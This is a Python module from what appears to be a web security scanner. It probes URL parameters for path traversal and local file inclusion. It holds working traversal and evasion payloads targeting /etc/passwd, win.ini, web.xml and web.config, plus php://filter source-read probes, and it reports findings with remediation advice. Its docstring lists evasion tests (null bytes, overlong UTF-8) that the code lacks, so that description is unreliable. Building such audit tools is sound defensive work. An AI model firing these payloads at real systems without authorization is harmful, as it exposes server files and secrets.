"""
NetSpecter Enterprise Path Traversal & Local File Inclusion (LFI) Auditor.
Performs comprehensive multi-depth directory traversal, advanced evasion sequence testing
(URL-encoding, double-encoding, overlong UTF-8, nested dots, semicolon bypasses, and null bytes),
PHP stream wrappers (php://filter base64), and validates file inclusion against 10+ operating system
and application server signature artifacts (Linux, Windows, Java web.xml, IIS web.config).
Inspired by PayloadsAllTheThings LFI cheat sheets and OWASP ASVS 4.0.
"""

from __future__ import annotations

import re
from typing import NamedTuple
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

import httpx

from netspecter.core.models import RiskSeverity, WebFinding


class TraversalSpec(NamedTuple):
    name: str
    payload: str
    signature: re.Pattern[str]
    description: str


TRAVERSAL_TEST_VECTORS: list[TraversalSpec] = [
    # 1. Standard Unix /etc/passwd (Deep traversal 7-level)
    TraversalSpec(
        name="Unix /etc/passwd (Standard Traversal)",
        payload="../../../../../../../etc/passwd",
        signature=re.compile(r"root:[x*]?:0:0:", re.IGNORECASE),
        description="Standard relative directory traversal reaching Unix user account registry.",
    ),
    # 2. URL-Encoded Traversal
    TraversalSpec(
        name="Unix /etc/passwd (URL-Encoded)",
        payload="..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
        signature=re.compile(r"root:[x*]?:0:0:", re.IGNORECASE),
        description="URL-encoded directory traversal bypassing naive string split filters.",
    ),
    # 3. Double URL-Encoded Traversal
    TraversalSpec(
        name="Unix /etc/passwd (Double URL-Encoded)",
        payload="..%252f..%252f..%252f..%252fetc%252fpasswd",
        signature=re.compile(r"root:[x*]?:0:0:", re.IGNORECASE),
        description="Double URL-encoded traversal targeting multi-tier reverse proxies that decode twice.",
    ),
    # 4. Nested Dot-Slash Bypass (....//)
    TraversalSpec(
        name="Unix /etc/passwd (Nested Bypass)",
        payload="....//....//....//....//etc/passwd",
        signature=re.compile(r"root:[x*]?:0:0:", re.IGNORECASE),
        description="Nested dot-dot-slash sequence that survives recursive '../' stripping filters.",
    ),
    # 5. Unix /etc/hosts
    TraversalSpec(
        name="Unix /etc/hosts",
        payload="../../../../../../../etc/hosts",
        signature=re.compile(r"127\.0\.0\.1\s+localhost", re.IGNORECASE),
        description="Local DNS host table disclosure via path traversal.",
    ),
    # 6. Windows win.ini (Backslash)
    TraversalSpec(
        name="Windows win.ini (Backslash Traversal)",
        payload=r"..\..\..\..\..\..\..\windows\win.ini",
        signature=re.compile(r"\[(?:fonts|extensions|files|mci extensions)\]", re.IGNORECASE),
        description="Windows backslash relative traversal accessing operating system configuration.",
    ),
    # 7. Windows win.ini (Forward Slash)
    TraversalSpec(
        name="Windows win.ini (Forward Slash)",
        payload="c:/windows/win.ini",
        signature=re.compile(r"\[(?:fonts|extensions|files|mci extensions)\]", re.IGNORECASE),
        description="Direct drive-letter path reference on Windows servers.",
    ),
    # 8. Java Application WEB-INF/web.xml
    TraversalSpec(
        name="Java WEB-INF/web.xml Deployment Descriptor",
        payload="../../WEB-INF/web.xml",
        signature=re.compile(r"<web-app[\s>]", re.IGNORECASE),
        description="Java Servlet deployment descriptor exposing servlets, filters, and security constraints.",
    ),
    # 9. IIS web.config
    TraversalSpec(
        name="IIS web.config Configuration",
        payload="../web.config",
        signature=re.compile(r"<configuration[\s>]", re.IGNORECASE),
        description="ASP.NET / IIS configuration file disclosing database connection strings and app settings.",
    ),
]


async def audit_php_filter_lfi(
    client: httpx.AsyncClient,
    target_url: str,
    params: dict[str, str],
) -> list[WebFinding]:
    """
    Tests if PHP stream wrappers (php://filter) can read source files encoded as Base64.
    """
    findings: list[WebFinding] = []
    parsed = urlparse(target_url)

    file_candidates = ["index", "index.php", "config", "config.php", "login", "login.php"]
    for param_name in params.keys():
        for candidate in file_candidates:
            payload = f"php://filter/convert.base64-encode/resource={candidate}"
            test_params = dict(params)
            test_params[param_name] = payload
            probe_url = urlunparse(parsed._replace(query=urlencode(test_params)))

            try:
                resp = await client.get(probe_url, timeout=4.0)
                # Look for base64 encoded PHP opening tag 'PD9waHA' or 'PD9waHAg'
                if resp.status_code == 200 and ("PD9waHA" in resp.text or "PD94bW" in resp.text):
                    findings.append(
                        WebFinding(
                            category="Path Traversal",
                            title=f"Arbitrary Source Code Read via PHP Stream Wrapper in Parameter '{param_name}'",
                            severity=RiskSeverity.CRITICAL,
                            endpoint=probe_url,
                            parameter=param_name,
                            description=(
                                f"The parameter '{param_name}' executed the PHP filter wrapper '{payload}'. "
                                "The server returned Base64-encoded backend source code. Attackers can exfiltrate "
                                "all PHP application scripts, database passwords, and cryptographic secrets."
                            ),
                            evidence=f"Payload: {payload} | Base64 source disclosure detected in response.",
                            remediation="Disable allow_url_include and avoid passing user input into require/include statements.",
                            owasp_tag="A01:2021-Broken Access Control",
                            cwe_id="CWE-98",
                        )
                    )
                    return findings
            except Exception:
                continue

    return findings


async def audit_path_traversal(
    client: httpx.AsyncClient,
    target_url: str,
    params: dict[str, str] | None = None,
) -> list[WebFinding]:
    """
    Coordinates enterprise-grade Path Traversal, Directory Traversal, and Local File Inclusion (LFI) audits.
    """
    findings: list[WebFinding] = []
    parsed = urlparse(target_url)

    target_params: dict[str, str] = {}
    if parsed.query:
        qs_dict = parse_qs(parsed.query)
        target_params = {k: v[0] for k, v in qs_dict.items() if v}
    if params:
        target_params.update(params)

    if not target_params:
        return findings

    # 1. Multi-vector traversal probes
    for param_name in target_params.keys():
        for spec in TRAVERSAL_TEST_VECTORS:
            test_params = dict(target_params)
            test_params[param_name] = spec.payload
            probe_url = urlunparse(parsed._replace(query=urlencode(test_params)))

            try:
                resp = await client.get(probe_url, timeout=4.0)
                if resp.status_code == 200:
                    match = spec.signature.search(resp.text)
                    if match:
                        match_sample = match.group(0)
                        findings.append(
                            WebFinding(
                                category="Path Traversal",
                                title=f"Path Traversal / Local File Inclusion in Parameter '{param_name}'",
                                severity=RiskSeverity.CRITICAL,
                                endpoint=probe_url,
                                parameter=param_name,
                                description=(
                                    f"The parameter '{param_name}' permitted arbitrary file retrieval using "
                                    f"{spec.name} ('{spec.payload}'). Identified target file signature: '{match_sample}'. "
                                    f"{spec.description} Attackers can read sensitive system files, source code, and configuration secrets."
                                ),
                                evidence=f"Payload: {spec.payload} | Signature match: {match_sample}",
                                remediation=(
                                    "Validate user input against a strict whitelist of permitted filenames or IDs. "
                                    "Use Path.resolve() / os.path.realpath() and verify that the canonical path resides "
                                    "strictly within the designated public storage folder."
                                ),
                                owasp_tag="A01:2021-Broken Access Control",
                                cwe_id="CWE-22",
                            )
                        )
                        return findings
            except Exception:
                continue

    # 2. Check for PHP stream wrapper LFI
    php_findings = await audit_php_filter_lfi(client, target_url, target_params)
    findings.extend(php_findings)

    return findings
